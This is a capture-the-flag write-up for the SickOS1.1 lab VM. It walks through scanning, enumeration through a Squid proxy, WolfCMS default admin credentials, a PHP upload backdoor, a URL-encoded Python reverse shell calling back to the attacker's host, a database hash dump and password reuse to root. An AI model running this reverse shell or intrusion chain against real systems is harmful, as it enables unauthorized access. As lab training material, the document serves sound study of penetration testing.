[Find the SickOS1.1 VM on vulnhub.com!](https://www.vulnhub.com/entry/sickos-11,132/)


Here we go again with another target from vulnhub.com. Starting off with the usual discovery / port scanning.

***
###Netdiscover:
    netdiscover -r 192.168.23.0/24

    Currently scanning: Finished!   |   Screen View: Unique Hosts 

    3 Captured ARP Req/Rep packets, from 3 hosts.   Total size: 180 
    _____________________________________________________________________________
      IP            At MAC Address      Count  Len   MAC Vendor 
    ----------------------------------------------------------------------------- 
    192.168.23.1    00:50:56:c0:00:01    01    060   VMWare, Inc. 
    192.168.23.131  00:0c:29:72:f0:49    01    060   VMware, Inc. 
    192.168.23.254  00:50:56:fe:54:f9    01    060   VMWare, Inc.


***
###Unicornscan:
    root@kali:~/sickOS1.1# unicornscan -r350 -mT 192.168.23.131:1-65535
    TCP open                     ssh[   22]         from 192.168.23.131  ttl 64
    TCP open                 ndl-aas[ 3128]         from 192.168.23.131  ttl 64

Alright, so we've got SSH and some unknown port. Let's pass this to Nmap and see what else we can enumerate.

***
###Nmap:
    Starting Nmap 6.49BETA4 ( https://nmap.org ) at 2016-07-06 06:49 EDT
    Nmap scan report for 192.168.23.131
    Host is up (0.00070s latency).
    PORT     STATE SERVICE    VERSION
    22/tcp   open  ssh        OpenSSH 5.9p1 Debian 5ubuntu1.1 (Ubuntu Linux; protocol 2.0)
    |_banner: SSH-2.0-OpenSSH_5.9p1 Debian-5ubuntu1.1
    | ssh-hostkey: 
    |   1024 09:3d:29:a0:da:48:14:c1:65:14:1e:6a:6c:37:04:09 (DSA)
    |   2048 84:63:e9:a8:8e:99:33:48:db:f6:d5:81:ab:f2:08:ec (RSA)
    |_  256 51:f6:eb:09:f6:b3:e6:91:ae:36:37:0c:c8:ee:34:27 (ECDSA)
    3128/tcp open  http-proxy Squid http proxy 3.1.19
    |_http-frontpage-login: false
    | http-headers: 
    |   Server: squid/3.1.19
    |   Mime-Version: 1.0  
    |   Date: Wed, 06 Jul 2016 06:50:24 GMT
    |   Content-Type: text/html
    |   Content-Length: 3151
    |   X-Squid-Error: ERR_INVALID_URL 0
    |   Vary: Accept-Language
    |   Content-Language: en
    |   X-Cache: MISS from localhost
    |   X-Cache-Lookup: NONE from localhost:3128
    |   Via: 1.0 localhost (squid/3.1.19)
    |   Connection: close
    |   
    |_  (Request type: GET)
    |_http-iis-webdav-vuln: ERROR: This web server is not supported. 
    |_http-methods: No Allow or Public header in OPTIONS response (status code 400)
    |_http-server-header: squid/3.1.19
    |_http-title: ERROR: The requested URL could not be retrieved
    |_unusual-port: http-proxy unexpected on port tcp/3128
    MAC Address: 00:0C:29:72:F0:49 (VMware)
    Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
    Device type: general purpose
    Running: Linux 3.X
    OS CPE: cpe:/o:linux:linux_kernel:3
    OS details: Linux 3.2 - 3.19
    Network Distance: 1 hop
    Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

    OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
    Nmap done: 1 IP address (1 host up) scanned in 64.93 seconds

So we've got ourselves an open Squid proxy. There doesn't seem to be any quick wins here but we can look into exploring the proxy to see what else we can find. Let's try to use it and see if we're able to access anything else.

***
###Proxy Exploration:
By configuring the local browser to utilize the proxy, we can navigate to http://localhost and get this new resource:

![](https://raw.githubusercontent.com/mbs3c/sickos1.1-ctf-writeup/master/localhost.png)

**GREAT!** Now let's see what else we can figure out as this clearly looks like it may be the path forward.

    root@kali:~# dirb http://localhost -p 192.168.23.131:3128

    -----------------
    DIRB v2.22    
    By The Dark Raver
    -----------------

    START_TIME: Wed Jul  6 06:53:34 2016
    URL_BASE: http://localhost/
    WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt
    PROXY: 192.168.23.131:3128

    -----------------

    GENERATED WORDS: 4612                                                          

    ---- Scanning URL: http://localhost/ ----
    + http://localhost/cgi-bin/ (CODE:403|SIZE:285)                                
    + http://localhost/connect (CODE:200|SIZE:109)                                 
    + http://localhost/index (CODE:200|SIZE:21)                                    
    + http://localhost/index.php (CODE:200|SIZE:21)                                
    + http://localhost/robots (CODE:200|SIZE:45)                                   
    + http://localhost/robots.txt (CODE:200|SIZE:45)                               
    + http://localhost/server-status (CODE:200|SIZE:3905)

Taking a peek at robots.txt provides us with what looks like a WolfCMS installation:

![](https://raw.githubusercontent.com/mbs3c/sickos1.1-ctf-writeup/master/wolfcms.png)

Let's explore some of the available files just to be on the safe side:

    wget -e use_proxy=yes -e http_proxy=192.168.23.131:3128 http://localhost/connect

Contents of 'connect':

    #!/usr/bin/python

    print "I Try to connect things very frequently\n"
    print "You may want to try my services"

Maybe a bit of a hint? Who knows, let's move on!

***
###WolfCMS:

Trying to enumerate WolfCMS further with Nikto:

    root@kali:~/sickOS1.1# nikto -useproxy 192.168.23.131:3128 -h http://localhost/wolfcms
    - Nikto v2.1.6
    ---------------------------------------------------------------------------
    + Target IP:          (proxied)
    + Target Hostname:    localhost
    + Target Port:        80
    + Proxy:              192.168.23.131:3128
    + Start Time:         2016-07-06 06:59:24 (GMT-4)
    ---------------------------------------------------------------------------
    + Server: Apache/2.2.22 (Ubuntu)
    + Cookie PHPSESSID created without the httponly flag
    + Retrieved via header: 1.0 localhost (squid/3.1.19)
    + Retrieved x-powered-by header: PHP/5.3.10-1ubuntu3.21
    + The anti-clickjacking X-Frame-Options header is not present.
    + The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
    + Uncommon header 'x-cache' found, with contents: MISS from localhost
    + Uncommon header 'x-cache-lookup' found, with contents: MISS from localhost:3128
    + The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
    + No CGI Directories found (use '-C all' to force check all possible dirs)
    + Server leaks inodes via ETags, header found with file /wolfcms/robots.txt, inode: 265378, size: 0, mtime: Fri Dec  4 19:45:33 2015
    + Server banner has changed from 'Apache/2.2.22 (Ubuntu)' to 'squid/3.1.19' which may suggest a WAF, load balancer or proxy is in place
    + Uncommon header 'x-squid-error' found, with contents: ERR_INVALID_REQ 0
    + Uncommon header 'tcn' found, with contents: list
    + Apache mod_negotiation is enabled with MultiViews, which allows attackers to easily brute force file names. See   http://www.wisec.it/sectou.php?id=4698ebdc59d15. The following alternatives for 'index' were found: index.php
    + Apache/2.2.22 appears to be outdated (current is at least Apache/2.4.12). Apache 2.0.65 (final release) and 2.2.29 are also current.
    + Allowed HTTP Methods: GET, HEAD, POST, OPTIONS (May be proxy's methods, not server's)
    + Web Server returns a valid response with junk HTTP methods, this may cause false positives.
    + /wolfcms/config.php: PHP Config file may contain database IDs and passwords.
    + /wolfcms/config/: Configuration information may be available remotely.
    + OSVDB-12184: /wolfcms/?=PHPB8B5F2A0-3C92-11d3-A3A9-4C7B08C10000: PHP reveals potentially sensitive information via certain HTTP requests that contain specific QUERY strings.
    + OSVDB-12184: /wolfcms/?=PHPE9568F36-D428-11d2-A769-00AA001ACF42: PHP reveals potentially sensitive information via certain HTTP requests that contain specific QUERY strings.
    + OSVDB-12184: /wolfcms/?=PHPE9568F34-D428-11d2-A769-00AA001ACF42: PHP reveals potentially sensitive information via certain HTTP requests that contain specific QUERY strings.
    + OSVDB-12184: /wolfcms/?=PHPE9568F35-D428-11d2-A769-00AA001ACF42: PHP reveals potentially sensitive information via certain HTTP requests that contain specific QUERY strings.
    + OSVDB-3092: /wolfcms/config/checks.txt: This might be interesting...
    + OSVDB-3268: /wolfcms/public/: Directory indexing found.
    + OSVDB-3092: /wolfcms/public/: This might be interesting...
    + OSVDB-3093: /wolfcms/config/html/cnf_gi.htm: This might be interesting... has been seen in web logs from an unknown scanner.
    + OSVDB-3268: /wolfcms/docs/: Directory indexing found.
    + /wolfcms/config/config.txt: Configuration file found.
    + /wolfcms/config/readme.txt: Readme file found.
    + 7357 requests: 0 error(s) and 28 item(s) reported on remote host
    + End Time:           2016-07-06 06:59:43 (GMT-4) (19 seconds)
    ---------------------------------------------------------------------------
    + 1 host(s) tested


dirb:

    root@kali:~/sickOS1.1# dirb http://localhost/wolfcms/ -p 192.168.23.131:3128

    -----------------
    DIRB v2.22    
    By The Dark Raver
    -----------------

    START_TIME: Wed Jul  6 07:01:11 2016
    URL_BASE: http://localhost/wolfcms/
    WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt
    PROXY: 192.168.23.131:3128

    -----------------

    GENERATED WORDS: 4612                                                          

    ---- Scanning URL: http://localhost/wolfcms/ ----
    + http://localhost/wolfcms/composer (CODE:200|SIZE:403)                                                                                                                                                
    + http://localhost/wolfcms/config (CODE:200|SIZE:0)                                                                                                                                                    
    ==> DIRECTORY: http://localhost/wolfcms/docs/                                                                                                                                                          
    + http://localhost/wolfcms/favicon.ico (CODE:200|SIZE:894)                                                                                                                                             
    + http://localhost/wolfcms/index (CODE:200|SIZE:3975)                                                                                                                                                  
    + http://localhost/wolfcms/index.php (CODE:200|SIZE:3975)                                                                                                                                              
    ==> DIRECTORY: http://localhost/wolfcms/public/                                                                                                                                                        
    + http://localhost/wolfcms/robots (CODE:200|SIZE:0)                                                                                                                                                    
    + http://localhost/wolfcms/robots.txt (CODE:200|SIZE:0)                                                                                                                                                
                                                                                                                                                                                                       
    ---- Entering directory: http://localhost/wolfcms/docs/ ----
    (!) WARNING: Directory IS LISTABLE. No need to scan it.                        
        (Use mode '-w' if you want to scan it anyway)
                                                                                                                                                                                                       
    ---- Entering directory: http://localhost/wolfcms/public/ ----
    (!) WARNING: Directory IS LISTABLE. No need to scan it.                        
        (Use mode '-w' if you want to scan it anyway)
                                                                               
    -----------------
    END_TIME: Wed Jul  6 07:01:13 2016
    DOWNLOADED: 4612 - FOUND: 7



Poking around a bit more, decide to look for promising vulnerabilities within WolfCMS. [This](https://www.exploit-db.com/exploits/38000/) is easily accomplished as default 'admin:admin' credentials were left configured:

![](https://raw.githubusercontent.com/mbs3c/sickos1.1-ctf-writeup/master/upload-backdoor.png)

Code execution was then accomplished with the following:

![](https://raw.githubusercontent.com/mbs3c/sickos1.1-ctf-writeup/master/remote-code-execution-id.png)

The following Python code was used to pop a shell:

    http://localhost/wolfcms/public/upload.php?cmd=python%20-c%20%27import%20socket,subprocess,os;s=socket.socket%28socket.AF_INET,socket.SOCK_STREAM%29;s.connect%28%28%22192.168.23.129%22,443%29%29;os.dup2%28s.fileno%28%29,0%29;%20os.dup2%28s.fileno%28%29,1%29;%20os.dup2%28s.fileno%28%29,2%29;p=subprocess.call%28[%22/bin/sh%22,%22-i%22]%29;%27

![](https://raw.githubusercontent.com/mbs3c/sickos1.1-ctf-writeup/master/initial-shell.png)

Time to explore the system and see what can be found:

![](https://raw.githubusercontent.com/mbs3c/sickos1.1-ctf-writeup/master/mysqldb-config-wolfcms.png)

    mysql> use wolf;
    use wolf;
    Reading table information for completion of table and column names
    You can turn off this feature to get a quicker startup with -A

    Database changed
    mysql> show tables; 
    show tables;
    +-----------------+
    | Tables_in_wolf  |
    +-----------------+
    | cron            |
    | layout          |
    | page            |
    | page_part       |
    | page_tag        |
    | permission      |
    | plugin_settings |
    | role            |
    | role_permission |
    | secure_token    |
    | setting         |
    | snippet         |
    | tag             |
    | user            |
    | user_role       |
    +-----------------+
    15 rows in set (0.00 sec)

    mysql> select * from user; 
    select * from user;
    +----+---------------+--------------------+----------+----------------------------------------------------------------------------------------------------------------------------------+------------------------------------------------------------------+----------+---------------------+--------------+---------------+---------------------+---------------------+---------------+---------------+
    | id | name          | email              | username | password                                                                                                                             | salt                                                             | language | last_login          | last_failure |     failure_count | created_on          | updated_on          | created_by_id | updated_by_id |
    +----+---------------+--------------------+----------+----------------------------------------------------------------------------------------------------------------------------------+------------------------------------------------------------------+----------+---------------------+--------------+---------------+---------------------+---------------------+---------------+---------------+
    |  1 | Administrator | admin@yoursite.com | admin    |     3a1be46a798dce0d880f633ce195b676839a0ce344c917a7ea1270816dcb649ce1e2b811b56fe93c9d3c4e679151180129ee9483ea39bff4d4578c4be6c77e1f | 6806b774443f2c34231eceddf156a42d3c26a2b5219ee9d55f5e3c9aea534167 | en       | 2016-07-06 12:34:55 | NULL             |             0 | 2015-12-05 06:25:06 | 2016-07-06 12:34:55 |             1 |          NULL |
    +----+---------------+--------------------+----------+----------------------------------------------------------------------------------------------------------------------------------+------------------------------------------------------------------+----------+---------------------+--------------+---------------+---------------------+---------------------+---------------+---------------+
    1 row in set (0.00 sec)

Fiddling around, I decided to try some password reuse after finding that the 'sickos' user exists from /etc/passwd.
Sure enough...

![](https://raw.githubusercontent.com/mbs3c/sickos1.1-ctf-writeup/master/password-reuse.png)

And the final piece:

![](https://raw.githubusercontent.com/mbs3c/sickos1.1-ctf-writeup/master/rooted-with-sudo.png)

...until next time!